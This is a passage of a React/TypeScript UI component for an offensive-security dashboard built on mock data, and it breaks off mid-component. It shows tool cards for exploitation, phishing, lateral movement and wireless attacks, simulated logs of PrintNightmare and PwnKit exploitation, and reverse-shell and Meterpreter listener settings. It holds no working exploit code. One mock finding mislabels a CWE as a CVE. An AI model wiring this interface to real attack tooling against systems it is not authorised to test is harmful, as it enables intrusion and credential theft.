'use client';

import React, { useState, useEffect, useCallback, useRef } from 'react';
import {
  Skull,
  Crosshair,
  ShieldOff,
  Sword,
  Zap,
  Radio,
  LockKeyholeOpen,
  Terminal,
  Bug,
  Network,
  Wifi,
  Key,
  FileWarning,
  Eye,
  Target,
  Bomb,
  Flame,
  Cpu,
  Database,
  Globe,
  Code,
  UserX,
  AlertTriangle,
  Play,
  Pause,
  Settings,
  Save,
  Download,
  Upload,
  RefreshCw,
  Power,
  Activity,
  Clock,
  CheckCircle2,
  XCircle,
  ChevronDown,
  ChevronRight,
  X,
  Maximize2,
  Minimize2,
  Copy,
  Trash2,
  Plus,
  Search,
  Filter,
  ArrowUpRight,
  ArrowDownRight,
  Shield,
  Sword as SwordIcon,
  Globe2,
  Lock,
  Unlock,
  EyeOff,
  Volume2,
  VolumeX,
  Bell,
  BellOff,
  HardDrive,
  MemoryStick,
  Thermometer,
  Gauge,
  Radar,
  Satellite,
  Signal,
  RadioTower,
  Bluetooth,
  Usb,
  Fingerprint,
  KeyRound,
  FileCode,
  FileText,
  FolderOpen,
  Archive,
  Package,
  Layers,
  GitBranch,
  Link2,
  Unlink,
  Plug,
  PlugZap,
  Battery,
  BatteryCharging,
  ZapOff,
  Timer,
  TimerReset,
  Hourglass,
  Calendar,
  BarChart3,
  PieChart,
  TrendingUp,
  TrendingDown,
  Minus,
  PlusCircle,
  MinusCircle,
  RotateCcw,
  RotateCw,
  SkipForward,
  SkipBack,
  FastForward,
  Rewind,
  Square,
  Circle,
  TriangleAlert,
  Info,
  HelpCircle,
  MessageSquare,
  Send,
  Paperclip,
  Image,
  Camera,
  Video,
  Mic,
  MicOff,
  Monitor,
  Smartphone,
  Tablet,
  Laptop,
  Server,
  Cloud,
  CloudDownload,
  CloudUpload,
  Database as DbIcon,
  Table,
  Columns,
  Rows,
  Grid3X3,
  List,
  LayoutGrid,
  PanelLeft,
  PanelLeftClose,
  PanelRight,
  PanelRightClose,
  SplitSquareHorizontal,
  SplitSquareVertical,
  Move,
  MousePointerClick,
  Hand,
  Pointer,
  PenTool,
  Eraser,
  Paintbrush,
  Palette,
  Type,
  Bold,
  Italic,
  Underline,
  AlignLeft,
  AlignCenter,
  AlignRight,
  AlignJustify,
  Indent,
  Outdent,
  ListOrdered,
  ListChecks,
  Quote,
  Heading1,
  Heading2,
  Heading3,
  Heading4,
  Heading5,
  Heading6,
  Minimize,
  Maximize,
  ZoomIn,
  ZoomOut,
  Fullscreen,
  Minimize as ExitFullscreenIcon,
  ExternalLink,
  Link as InternalLinkIcon,
  Hash,
  AtSign,
  Slash,
  Slash as BackslashIcon,
  Braces,
  Parentheses,
  Brackets,
  Code as AngleBracketIcon,
  DollarSign,
  Percent,
  PoundSterling,
  Euro,
  CircleDollarSign as YenIcon,
  Bitcoin,
  CreditCard,
  Wallet,
  Receipt,
  Calculator,
  Scale,
  Gavel,
  Scale as BalanceIcon,
  Heart,
  Star,
  Flag,
  Bookmark,
  Tag,
  Stamp,
  Award,
  Trophy,
  Medal,
  Crown,
  Gem,
  Sparkles,
  Wand2,
  Wand2 as MagicWandIcon,
  PartyPopper,
  PartyPopper as ConfettiIcon,
  Gift,
  Cake,
  CandlestickChart,
  LineChart,
  AreaChart,
  ScatterChart,
} from 'lucide-react';
import { Card, CardContent, CardDescription, CardHeader, CardTitle } from '@/components/ui/card';
import { Button } from '@/components/ui/button';
import { Badge } from '@/components/ui/badge';
import { Input } from '@/components/ui/input';
import { Textarea } from '@/components/ui/textarea';
import { Tabs, TabsContent, TabsList, TabsTrigger } from '@/components/ui/tabs';
import {
  Select,
  SelectContent,
  SelectItem,
  SelectTrigger,
  SelectValue,
} from '@/components/ui/select';
import { Switch } from '@/components/ui/switch';
import { Slider } from '@/components/ui/slider';
import { Progress } from '@/components/ui/progress';
import { Separator } from '@/components/ui/separator';
import { ScrollArea } from '@/components/ui/scroll-area';
import {
  Dialog,
  DialogContent,
  DialogDescription,
  DialogHeader,
  DialogTitle,
  DialogTrigger,
} from '@/components/ui/dialog';
import {
  DropdownMenu,
  DropdownMenuContent,
  DropdownMenuItem,
  DropdownMenuSeparator,
  DropdownMenuTrigger,
} from '@/components/ui/dropdown-menu';
import { Tooltip, TooltipContent, TooltipProvider, TooltipTrigger } from '@/components/ui/tooltip';

// ============================================================================
// TYPES AND INTERFACES
// ============================================================================

interface ToolConfig {
  id: string;
  name: string;
  port: number;
  category: ToolCategory;
  description: string;
  icon: React.ElementType;
  status: 'online' | 'offline' | 'error' | 'running';
  dangerLevel: 'safe' | 'moderate' | 'dangerous';
  lastUsed: string;
  version: string;
  features: string[];
}

type ToolCategory =
  | 'exploitation'
  | 'privesc'
  | 'lateral'
  | 'credential'
  | 'network'
  | 'crypto'
  | 'wireless';

interface Operation {
  id: string;
  toolId: string;
  toolName: string;
  target: string;
  status: 'running' | 'completed' | 'failed' | 'queued';
  startTime: string;
  endTime?: string;
  progress: number;
  results?: OperationResult[];
}

interface OperationResult {
  timestamp: string;
  type: 'info' | 'success' | 'warning' | 'error' | 'vuln';
  message: string;
  data?: Record<string, unknown>;
}

interface Session {
  id: string;
  name: string;
  createdAt: string;
  updatedAt: string;
  operations: Operation[];
  notes: string;
  findings: Finding[];
}

interface Finding {
  id: string;
  severity: 'critical' | 'high' | 'medium' | 'low' | 'info';
  title: string;
  description: string;
  cve?: string;
  cvss?: number;
  evidence?: string;
  remediation?: string;
}

interface QuickAttack {
  id: string;
  name: string;
  description: string;
  tools: string[];
  icon: React.ElementType;
  dangerLevel: 'safe' | 'moderate' | 'dangerous';
  estimatedTime: string;
}

interface ListenerConfig {
  id: string;
  name: string;
  type: 'reverse' | 'bind' | 'meterpreter' | 'custom';
  host: string;
  port: number;
  protocol: 'tcp' | 'http' | 'https' | 'dns';
  payload: string;
  encoding: string;
  active: boolean;
}

interface GlobalSettings {
  operationMode: 'stealth' | 'aggressive' | 'automated';
  defaultPayload: string;
  encoding: string;
  timeout: number;
  maxRetries: number;
  verboseLogging: boolean;
  autoSave: boolean;
  notifications: boolean;
  soundEffects: boolean;
  darkMode: boolean;
  terminalFont: string;
  terminalFontSize: number;
  consoleHistorySize: number;
}

// ============================================================================
// MOCK DATA
// ============================================================================

const TOOLS_DATA: ToolConfig[] = [
  // EXPLOITATION TOOLS
  {
    id: 'exploit-framework',
    name: 'Exploit Framework',
    port: 3063,
    category: 'exploitation',
    description: '50+ CVE exploits, RCE database with automated exploitation capabilities',
    icon: Bug,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-15T14:32:00Z',
    version: '3.2.1',
    features: ['CVE Database', 'Auto-Exploitation', 'Payload Delivery', 'Evasion Modules'],
  },
  {
    id: 'payload-generator',
    name: 'Payload Generator',
    port: 3064,
    category: 'exploitation',
    description: 'Reverse shells, web shells, obfuscation and encoding engine',
    icon: Terminal,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-15T12:15:00Z',
    version: '2.8.0',
    features: ['Reverse Shells', 'Web Shells', 'Obfuscation', 'Multi-format Output'],
  },
  {
    id: 'web-exploit-kit',
    name: 'Web Exploit Kit',
    port: 3067,
    category: 'exploitation',
    description: 'SSTI, XXE, Deserialization, HTTP Smuggling attack suite',
    icon: Globe,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-14T09:45:00Z',
    version: '4.1.0',
    features: ['SSTI Attacks', 'XXE Injection', 'Deserialization', 'HTTP Smuggling'],
  },
  // PRIVILEGE ESCALATION
  {
    id: 'privesc-toolkit',
    name: 'Linux/Windows Privesc',
    port: 3065,
    category: 'privesc',
    description: '70+ privilege escalation checks, kernel exploit database',
    icon: ShieldOff,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-15T11:20:00Z',
    version: '5.0.2',
    features: ['Linux Privesc', 'Windows UAC Bypass', 'Kernel Exploits', 'Service Misconfig'],
  },
  {
    id: 'post-exploitation',
    name: 'Post-Exploitation Pro',
    port: 3072,
    category: 'privesc',
    description: 'Pivoting, persistence mechanisms, data exfiltration toolkit',
    icon: Sword,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-13T16:30:00Z',
    version: '2.5.1',
    features: ['Pivoting', 'Persistence', 'Data Exfil', 'Lateral Movement'],
  },
  // LATERAL MOVEMENT
  {
    id: 'lateral-movement',
    name: 'Lateral Movement Toolkit',
    port: 3066,
    category: 'lateral',
    description: 'Pass-the-Hash, Pass-the-Ticket, Kerberoasting, DCSync attacks',
    icon: UserX,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-15T10:00:00Z',
    version: '3.0.0',
    features: ['PtH/PtT', 'Kerberoasting', 'DCSync', 'Golden Ticket'],
  },
  // CREDENTIAL HARVESTING
  {
    id: 'credential-harvester',
    name: 'Phishing/Credential Harvester',
    port: 3068,
    category: 'credential',
    description: '10+ phishing templates, email campaign management system',
    icon: Key,
    status: 'online',
    dangerLevel: 'moderate',
    lastUsed: '2024-01-14T14:00:00Z',
    version: '4.2.0',
    features: ['Phishing Templates', 'Credential Capture', 'Email Campaigns', 'Clone Sites'],
  },
  // NETWORK ATTACKS
  {
    id: 'network-attacks',
    name: 'Network Attack Suite',
    port: 3069,
    category: 'network',
    description: 'ARP spoofing, DNS poisoning, MITM attacks, VLAN hopping',
    icon: Network,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-15T08:45:00Z',
    version: '3.7.1',
    features: ['ARP Spoofing', 'DNS Poison', 'MITM', 'VLAN Hopping'],
  },
  // CRYPTO ATTACKS
  {
    id: 'crypto-attacks',
    name: 'Crypto Attack Suite',
    port: 3070,
    category: 'crypto',
    description: 'Hash cracking, RSA attacks, padding oracle, side-channel analysis',
    icon: LockKeyholeOpen,
    status: 'online',
    dangerLevel: 'moderate',
    lastUsed: '2024-01-13T13:20:00Z',
    version: '2.3.0',
    features: ['Hash Cracking', 'RSA Attacks', 'Padding Oracle', 'Side-channel'],
  },
  // WIRELESS HACKING
  {
    id: 'wireless-hacking',
    name: 'Wireless Hacking Suite',
    port: 3071,
    category: 'wireless',
    description: 'WPA/WPA2 cracking, evil twin attacks, BLE exploitation',
    icon: Wifi,
    status: 'online',
    dangerLevel: 'dangerous',
    lastUsed: '2024-01-14T11:30:00Z',
    version: '4.0.1',
    features: ['WPA Cracking', 'Evil Twin', 'BLE Attacks', 'RFID Cloning'],
  },
];

const QUICK_ATTACKS: QuickAttack[] = [
  {
    id: 'full-pentest',
    name: 'Full Pentest Chain',
    description: 'Complete penetration testing sequence from recon to report',
    tools: ['exploit-framework', 'privesc-toolkit', 'post-exploitation'],
    icon: Target,
    dangerLevel: 'dangerous',
    estimatedTime: '2-4 hours',
  },
  {
    id: 'web-app-attack',
    name: 'Web Application Assault',
    description: 'Comprehensive web application security assessment',
    tools: ['web-exploit-kit', 'payload-generator', 'credential-harvester'],
    icon: Globe,
    dangerLevel: 'dangerous',
    estimatedTime: '1-2 hours',
  },
  {
    id: 'network-takeover',
    name: 'Network Domain Takeover',
    description: 'Full Active Directory compromise sequence',
    tools: ['lateral-movement', 'privesc-toolkit', 'credential-harvester'],
    icon: Network,
    dangerLevel: 'dangerous',
    estimatedTime: '3-6 hours',
  },
  {
    id: 'wireless-assault',
    name: 'Wireless Infrastructure Attack',
    description: 'Complete wireless network penetration testing',
    tools: ['wireless-hacking', 'network-attacks', 'crypto-attacks'],
    icon: Wifi,
    dangerLevel: 'dangerous',
    estimatedTime: '1-3 hours',
  },
  {
    id: 'quick-recon',
    name: 'Rapid Reconnaissance',
    description: 'Fast information gathering and vulnerability scanning',
    tools: ['exploit-framework', 'web-exploit-kit'],
    icon: Eye,
    dangerLevel: 'safe',
    estimatedTime: '15-30 min',
  },
  {
    id: 'cred-harvest',
    name: 'Credential Harvesting',
    description: 'Targeted credential capture and hash extraction',
    tools: ['credential-harvester', 'crypto-attacks', 'lateral-movement'],
    icon: Key,
    dangerLevel: 'moderate',
    estimatedTime: '30-60 min',
  },
];

const SAMPLE_OPERATIONS: Operation[] = [
  {
    id: 'op-001',
    toolId: 'exploit-framework',
    toolName: 'Exploit Framework',
    target: '192.168.1.100',
    status: 'running',
    startTime: '2024-01-15T14:35:00Z',
    progress: 67,
    results: [
      { timestamp: '14:35:01', type: 'info', message: 'Initializing exploit framework v3.2.1...' },
      { timestamp: '14:35:02', type: 'info', message: 'Loading CVE database (50,247 entries)...' },
      { timestamp: '14:35:05', type: 'success', message: 'Target identified: Windows Server 2019 (Build 17763)' },
      { timestamp: '14:35:10', type: 'info', message: 'Scanning for known vulnerabilities...' },
      { timestamp: '14:35:25', type: 'warning', message: 'Potential CVE-2020-0787 detected (RCE in BITS)' },
      { timestamp: '14:35:40', type: 'vuln', message: 'CVE-2021-1675 confirmed - PrintNightmare vulnerability present!' },
      { timestamp: '14:36:00', type: 'success', message: 'Exploit payload generated and encoded' },
      { timestamp: '14:36:15', type: 'info', message: 'Attempting exploitation via SMB pipe...' },
    ],
  },
  {
    id: 'op-002',
    toolId: 'privesc-toolkit',
    toolName: 'Linux/Windows Privesc',
    target: '10.0.0.55',
    status: 'completed',
    startTime: '2024-01-15T11:20:00Z',
    endTime: '2024-01-15T11:45:00Z',
    progress: 100,
    results: [
      { timestamp: '11:20:01', type: 'info', message: 'Starting privilege escalation scan on 10.0.0.55' },
      { timestamp: '11:20:05', type: 'success', message: 'Connected via SSH as user: webadmin' },
      { timestamp: '11:20:10', type: 'info', message: 'Running Linux privesc enumeration (70+ checks)' },
      { timestamp: '11:22:30', type: 'warning', message: 'SUID binary found: /usr/bin/find (unusual permissions)' },
      { timestamp: '11:23:15', type: 'vuln', message: 'CVE-2021-4034 - Polkit pkexec local privilege escalation!' },
      { timestamp: '11:25:00', type: 'success', message: 'Root access obtained! UID=0 GID=0' },
      { timestamp: '11:45:00', type: 'info', message: 'Operation completed successfully' },
    ],
  },
  {
    id: 'op-003',
    toolId: 'web-exploit-kit',
    toolName: 'Web Exploit Kit',
    target: 'https://target.example.com',
    status: 'failed',
    startTime: '2024-01-14T09:45:00Z',
    endTime: '2024-01-14T10:15:00Z',
    progress: 45,
    results: [
      { timestamp: '09:45:01', type: 'info', message: 'Initializing Web Exploit Kit v4.1.0' },
      { timestamp: '09:45:03', type: 'info', message: 'Target: https://target.example.com' },
      { timestamp: '09:45:10', type: 'success', message: 'SSL/TLS handshake complete (TLS 1.3)' },
      { timestamp: '09:46:00', type: 'info', message: 'Fingerprinting web application technology stack...' },
      { timestamp: '09:47:30', type: 'success', message: 'Detected: Nginx 1.18.0 + Python Flask 2.0 + Jinja2' },
      { timestamp: '09:48:00', type: 'info', message: 'Testing for Server-Side Template Injection (SSTI)...' },
      { timestamp: '09:52:00', type: 'error', message: 'Connection timeout - WAF blocking requests' },
      { timestamp: '10:15:00', type: 'error', message: 'Operation aborted after multiple WAF bypass failures' },
    ],
  },
];

const SAMPLE_FINDINGS: Finding[] = [
  {
    id: 'find-001',
    severity: 'critical',
    title: 'Remote Code Execution via PrintNightmare',
    description: 'The target Windows Server is vulnerable to CVE-2021-1675 (Print Spooler RCE). An authenticated attacker can execute arbitrary code with SYSTEM privileges.',
    cve: 'CVE-2021-1675',
    cvss: 9.3,
    evidence: 'Spooler service running on port RPC/TCP: print spooler service is enabled and vulnerable to the PrintNightmare exploit chain.',
    remediation: 'Apply Microsoft security update KB5004945 or later. Disable Print Spooler service if not required.',
  },
  {
    id: 'find-002',
    severity: 'high',
    title: 'Polkit Privilege Escalation (PwnKit)',
    description: 'The polkit pkexec utility is vulnerable to local privilege escalation allowing any unprivileged user to gain root access.',
    cve: 'CWE-787',
    cvss: 8.8,
    evidence: '/usr/bin/pkexec exists and is SUID root. System running vulnerable polkit version < 0.105-26.',
    remediation: 'Update polkit to version 0.105-26 or later. Apply distribution-specific patches immediately.',
  },
  {
    id: 'find-003',
    severity: 'medium',
    title: 'Information Disclosure via Debug Endpoint',
    description: 'Application exposes debug endpoint /debug/info containing sensitive configuration data including database credentials.',
    cve: '',
    cvss: 5.3,
    evidence: 'GET /debug/info returns JSON with DB connection strings, API keys, and internal IP addresses.',
    remediation: 'Remove debug endpoints from production. Implement proper environment-based feature flags.',
  },
  {
    id: 'find-004',
    severity: 'low',
    title: 'Missing Security Headers',
    description: 'Response missing recommended security headers including Content-Security-Policy, X-Frame-Options, and Strict-Transport-Security.',
    cve: '',
    cvss: 2.6,
    evidence: 'Security header scan shows: CSP=missing, XFO=missing, HSTS=missing, XCTO=missing',
    remediation: 'Implement comprehensive security headers. Use helmet.js or equivalent middleware.',
  },
];

const DEFAULT_LISTENERS: ListenerConfig[] = [
  {
    id: 'list-001',
    name: 'Default Reverse Shell',
    type: 'reverse',
    host: '0.0.0.0',
    port: 4444,
    protocol: 'tcp',
    payload: 'reverse_shell_tcp',
    encoding: 'base64',
    active: false,
  },
  {
    id: 'list-002',
    name: 'Meterpreter Handler',
    type: 'meterpreter',
    host: '0.0.0.0',
    port: 5555,
    protocol: 'tcp',
    payload: 'windows/meterpreter/reverse_tcp',
    encoding: 'x86/shikata_ga_nai',
    active: true,
  },
  {
    id: 'list-003',
    name: 'HTTP Reverse',
    type: 'reverse',
    host: '0.0.0.0',
    port: 8080,
    protocol: 'http',
    payload: 'php/reverse_php',
    encoding: 'base64',
    active: false,
  },
];

const DEFAULT_SETTINGS: GlobalSettings = {
  operationMode: 'stealth',
  defaultPayload: 'reverse_shell_tcp',
  encoding: 'base64',
  timeout: 300,
  maxRetries: 3,
  verboseLogging: true,
  autoSave: true,
  notifications: true,
  soundEffects: false,
  darkMode: true,
  terminalFont: 'JetBrains Mono',
  terminalFontSize: 14,
  consoleHistorySize: 1000,
};

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function getStatusColor(status: ToolConfig['status']): string {
  switch (status) {
    case 'online':
      return 'bg-emerald-500';
    case 'offline':
      return 'bg-gray-500';
    case 'error':
      return 'bg-red-500';
    case 'running':
      return 'bg-amber-500 animate-pulse';
    default:
      return 'bg-gray-500';
  }
}

function getDangerColor(level: ToolConfig['dangerLevel']): string {
  switch (level) {
    case 'safe':
      return 'text-emerald-400 bg-emerald-400/10 border-emerald-400/30';
    case 'moderate':
      return 'text-amber-400 bg-amber-400/10 border-amber-400/30';
    case 'dangerous':
      return 'text-red-400 bg-red-400/10 border-red-400/30';
    default:
      return 'text-gray-400 bg-gray-400/10 border-gray-400/30';
  }
}

function getDangerIcon(level: ToolConfig['dangerLevel']): React.ReactNode {
  switch (level) {
    case 'safe':
      return <Shield className="w-4 h-4 text-emerald-400" />;
    case 'moderate':
      return <AlertTriangle className="w-4 h-4 text-amber-400" />;
    case 'dangerous':
      return <Skull className="w-4 h-4 text-red-400" />;
    default:
      return null;
  }
}

function getSeverityColor(severity: Finding['severity']): string {
  switch (severity) {
    case 'critical':
      return 'bg-red-500/20 text-red-300 border-red-500/50';
    case 'high':
      return 'bg-orange-500/20 text-orange-300 border-orange-500/50';
    case 'medium':
      return 'bg-yellow-500/20 text-yellow-300 border-yellow-500/50';
    case 'low':
      return 'bg-blue-500/20 text-blue-300 border-blue-500/50';
    case 'info':
      return 'bg-gray-500/20 text-gray-300 border-gray-500/50';
    default:
      return 'bg-gray-500/20 text-gray-300 border-gray-500/50';
  }
}

function getOperationStatusColor(status: Operation['status']): string {
  switch (status) {
    case 'running':
      return 'text-blue-400 bg-blue-400/10';
    case 'completed':
      return 'text-green-400 bg-green-400/10';
    case 'failed':
      return 'text-red-400 bg-red-400/10';
    case 'queued':
      return 'text-yellow-400 bg-yellow-400/10';
    default:
      return 'text-gray-400 bg-gray-400/10';
  }
}

function getResultTypeColor(type: OperationResult['type']): string {
  switch (type) {
    case 'info':
      return 'text-blue-400';
    case 'success':
      return 'text-green-400';
    case 'warning':
      return 'text-yellow-400';
    case 'error':
      return 'text-red-400';
    case 'vuln':
      return 'text-orange-400 font-semibold';
    default:
      return 'text-gray-400';
  }
}

function formatTimestamp(isoString: string): string {
  const date = new Date(isoString);
  const now = new Date();
  const diffMs = now.getTime() - date.getTime();
  const diffMins = Math.floor(diffMs / 60000);
  const diffHours = Math.floor(diffMs / 3600000);
  const diffDays = Math.floor(diffMs / 86400000);

  if (diffMins < 1) return 'Just now';
  if (diffMins < 60) return `${diffMins}m ago`;
  if (diffHours < 24) return `${diffHours}h ago`;
  if (diffDays < 7) return `${diffDays}d ago`;
  return date.toLocaleDateString();
}

function generateId(): string {
  return `id-${Date.now()}-${Math.random().toString(36).substr(2, 9)}`;
}

// ============================================================================
// SUB-COMPONENTS
// ============================================================================

// Terminal Console Component
interface TerminalConsoleProps {
  output: OperationResult[];
  title?: string;
  maxHeight?: string;
}

function TerminalConsole({ output, title = 'Terminal Output', maxHeight = '400px' }: TerminalConsoleProps) {
  const consoleEndRef = useRef<HTMLDivElement>(null);

  useEffect(() => {
    consoleEndRef.current?.scrollIntoView({ behavior: 'smooth' });
  }, [output]);

  return (
    <div className="rounded-lg overflow-hidden border border-gray-700 bg-[#0d1117]">
      {/* Terminal Header */}
      <div className="flex items-center justify-between px-4 py-2 bg-[#161b22] border-b border-gray-700">
        <div className="flex items-center gap-2">
          <div className="flex gap-1.5">
            <div className="w-3 h-3 rounded-full bg-red-500" />
            <div className="w-3 h-3 rounded-full bg-yellow-500" />
            <div className="w-3 h-3 rounded-full bg-green-500" />
          </div>
          <span className="text-sm text-gray-400 ml-2 font-mono">{title}</span>
        </div>
        <div className="flex items-center gap-2">
          <Button variant="ghost" size="sm" className="h-6 w-6 p-0 text-gray-400 hover:text-white">
            <Copy className="w-3.5 h-3.5" />
          </Button>
          <Button variant="ghost" size="sm" className="h-6 w-6 p-0 text-gray-400 hover:text-white">
            <Trash2 className="w-3.5 h-3.5" />
          </Button>
        </div>
      </div>

      {/* Terminal Body */}
      <ScrollArea style={{ maxHeight }} className="p-4 font-mono text-sm">
        <div className="space-y-1">
          {output.map((line, index) => (
            <div key={index} className={`flex gap-2 ${getResultTypeColor(line.type)}`}>
              <span className="text-gray-500 select-none shrink-0">[{line.timestamp}]</span>
              <span className="break-all">{line.message}</span>
            </div>
          ))}
          {output.length === 0 && (
            <div className="text-gray-500 italic">Awaiting output...</div>
          )}
          <div ref={consoleEndRef} />
        </div>
      </ScrollArea>

      {/* Terminal Input */}
      <div className="px-4 py-2 bg-[#161b22] border-t border-gray-700 flex items-center gap-2">
        <span className="text-green-400 font-mono">$</span>
        <Input
          placeholder="Enter command..."
          className="bg-transparent border-none text-green-400 placeholder:text-gray-600 focus-visible:ring-0 font-mono text-sm h-6"
        />
      </div>
    </div>
  );
}

// Status Indicator Component
interface StatusIndicatorProps {
  status: ToolConfig['status'];
  label?: boolean;
}

function StatusIndicator({ status, label = true }: StatusIndicatorProps) {
  return (
    <div className="flex items-center gap-1.5">
      <div className={`w-2.5 h-2.5 rounded-full ${getStatusColor(status)}`} />
      {label && (
        <span className={`text-xs capitalize ${
          status === 'online' ? 'text-emerald-400' :
          status === 'running' ? 'text-amber-400' :
          status === 'error' ? 'text-red-400' :
          'text-gray-400'
        }`}>
          {status}
        </span>
      )}
    </div>
  );
}

// Tool Card Component
interface ToolCardProps {
  tool: ToolConfig;
  onSelect: (tool: ToolConfig) => void;
  isSelected: boolean;
}

function ToolCard({ tool, onSelect, isSelected }: ToolCardProps) {
  const Icon = tool.icon;

  return (
    <Card
      className={`
        relative overflow-hidden cursor-pointer transition-all duration-300 group
        bg-gradient-to-br from-[#111827] to-[#0a0e17]
        border ${isSelected 
          ? 'border-red-500/50 shadow-lg shadow-red-500/20' 
          : 'border-gray-700/50 hover:border-gray-600'}
        hover:shadow-xl hover:shadow-black/30 hover:-translate-y-1
      `}
      onClick={() => onSelect(tool)}
    >
      {/* Glow effect on hover */}
      <div className="absolute inset-0 bg-gradient-to-r from-red-500/0 via-red-500/5 to-red-500/0 opacity-0 group-hover:opacity-100 transition-opacity duration-500" />

      <CardContent className="p-4 relative z-10">
        {/* Header */}
        <div className="flex items-start justify-between mb-3">
          <div className="flex items-center gap-3">
            <div className={`
              p-2.5 rounded-lg transition-colors
              ${isSelected ? 'bg-red-500/20' : 'bg-gray-800 group-hover:bg-gray-700'}
            `}>
              <Icon className={`w-5 h-5 ${isSelected ? 'text-red-400' : 'text-gray-400 group-hover:text-white'}`} />
            </div>
            <div>
              <h3 className={`font-semibold text-sm ${isSelected ? 'text-red-400' : 'text-white group-hover:text-red-400'} transition-colors`}>
                {tool.name}
              </h3>
              <div className="flex items-center gap-2 mt-0.5">
                <StatusIndicator status={tool.status} />
                <span className="text-xs text-gray-500">:{tool.port}</span>
              </div>
            </div>
          </div>

          {/* Danger Level Badge */}
          <TooltipProvider>
            <Tooltip>
              <TooltipTrigger asChild>
                <Badge variant="outline" className={`text-[10px] px-1.5 py-0 ${getDangerColor(tool.dangerLevel)}`}>
                  {getDangerIcon(tool.dangerLevel)}
                  <span className="ml-1 capitalize">{tool.dangerLevel}</span>
                </Badge>
              </TooltipTrigger>
              <TooltipContent>
                <p>Danger Level: {tool.dangerLevel}</p>
              </TooltipContent>
            </Tooltip>
          </TooltipProvider>
        </div>

        {/* Description */}
        <p className="text-xs text-gray-400 mb-3 line-clamp-2 leading-relaxed">
          {tool.description}
        </p>

        {/* Features Tags */}
        <div className="flex flex-wrap gap-1 mb-3">
          {tool.features.slice(0, 3).map((feature, idx) => (
            <Badge key={idx} variant="secondary" className="text-[10px] px-1.5 py-0 bg-gray-800 text-gray-400">
              {feature}
            </Badge>
          ))}
          {tool.features.length > 3 && (
            <Badge variant="secondary" className="text-[10px] px-1.5 py-0 bg-gray-800 text-gray-500">
              +{tool.features.length - 3}
            </Badge>
          )}
        </div>

        {/* Footer */}
        <div className="flex items-center justify-between pt-3 border-t border-gray-800">
          <span className="text-[10px] text-gray-500 flex items-center gap-1">
            <Clock className="w-3 h-3" />
            {formatTimestamp(tool.lastUsed)}
          </span>
          <Button
            size="sm"
            variant={isSelected ? "default" : "outline"}
            className={`h-7 text-xs gap-1 ${
              isSelected 
                ? 'bg-red-600 hover:bg-red-700 text-white' 
                : 'border-gray-700 text-gray-400 hover:text-white hover:border-red-500'
            }`}
            onClick={(e) => {
              e.stopPropagation();
              onSelect(tool);
            }}
          >
            <Play className="w-3 h-3" />
            Launch
          </Button>
        </div>
      </CardContent>
    </Card>
  );
}

// Category Section Component
interface CategorySectionProps {
  title: string;
  icon: React.ElementType;
  color: string;
  tools: ToolConfig[];
  selectedToolId: string | null;
  onSelectTool: (tool: ToolConfig) => void;
}

function CategorySection({
  title,
  icon: Icon,
  color,
  tools,
  selectedToolId,
  onSelectTool,
}: CategorySectionProps) {
  return (
    <div className="mb-8">
      {/* Category Header */}
      <div className="flex items-center gap-3 mb-4 pb-2 border-b border-gray-800">
        <div className={`p-2 rounded-lg ${color}`}>
          <Icon className="w-5 h-5 text-white" />
        </div>
        <div>
          <h2 className="text-lg font-bold text-white uppercase tracking-wider">{title}</h2>
          <p className="text-xs text-gray-500">{tools.length} tools available</p>
        </div>
        <div className="ml-auto flex items-center gap-2">
          {tools.map((t) => (
            <StatusIndicator key={t.id} status={t.status} label={false} />
          ))}
        </div>
      </div>

      {/* Tools Grid */}
      <div className="grid grid-cols-1 md:grid-cols-2 lg:grid-cols-3 gap-4">
        {tools.map((tool) => (
          <ToolCard
            key={tool.id}
            tool={tool}
            isSelected={selectedToolId === tool.id}
            onSelect={onSelectTool}
          />
        ))}
      </div>
    </div>
  );
}

// Tool Panel Component (Detailed View)
interface ToolPanelProps {
  tool: ToolConfig;
  onClose: () => void;
  operations: Operation[];
  onStartOperation: (toolId: string, target: string) => void;
}

function ToolPanel({ tool, onClose, operations, onStartOperation }: ToolPanelProps) {
  const [targetInput, setTargetInput] = useState('');
  const [activeTab, setActiveTab] = useState('console');
  const [selectedPayload, setSelectedPayload] = useState('default');
  const [encoding, setEncoding] = useState('base64');
  const [timeout, setTimeoutVal] = useState(300);
  const [showAdvanced, setShowAdvanced] = useState(false);
  
  const Icon = tool.icon;
  const toolOperations = operations.filter((op) => op.toolId === tool.id);
  const currentOp = toolOperations.find((op) => op.status === 'running');

  // Generate mock tool-specific content based on tool type
  const getToolSpecificOptions = () => {
    switch (tool.id) {
      case 'exploit-framework':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Target CVE</label>
              <Select defaultValue="auto">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="auto">Auto-detect</SelectItem>
                  <SelectItem value="cve-2021-1675">CVE-2021-1675 (PrintNightmare)</SelectItem>
                  <SelectItem value="cve-2020-0787">CVE-2020-0787 (BITS)</SelectItem>
                  <SelectItem value="cve-2019-0708">CVE-2019-0708 (BlueKeep)</SelectItem>
                  <SelectItem value="cve-2017-0144">CVE-2017-0144 (EternalBlue)</SelectItem>
                  <SelectItem value="cve-2021-44228">CVE-2021-44228 (Log4Shell)</SelectItem>
                </SelectContent>
              </Select>
            </div>
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Exploit Method</label>
              <Select defaultValue="automated">
                <SelectTrigger className="bg-gray-900 border-gray-700 text-white">
                  <SelectValue />
                </SelectTrigger>
                <SelectContent className="bg-gray-900 border-gray-700">
                  <SelectItem value="automated">Automated Chain</SelectItem>
                  <SelectItem value="manual">Manual Selection</SelectItem>
                  <SelectItem value="metasploit">Metasploit Module</SelectItem>
                  <SelectItem value="custom">Custom Payload</SelectItem>
                </SelectContent>
              </Select>
            </div>
          </div>
        );

      case 'payload-generator':
        return (
          <div className="space-y-4">
            <div>
              <label className="text-xs text-gray-400 mb-1 block">Payload Type</label>
              <Select defaultValue="reverse_tcp">
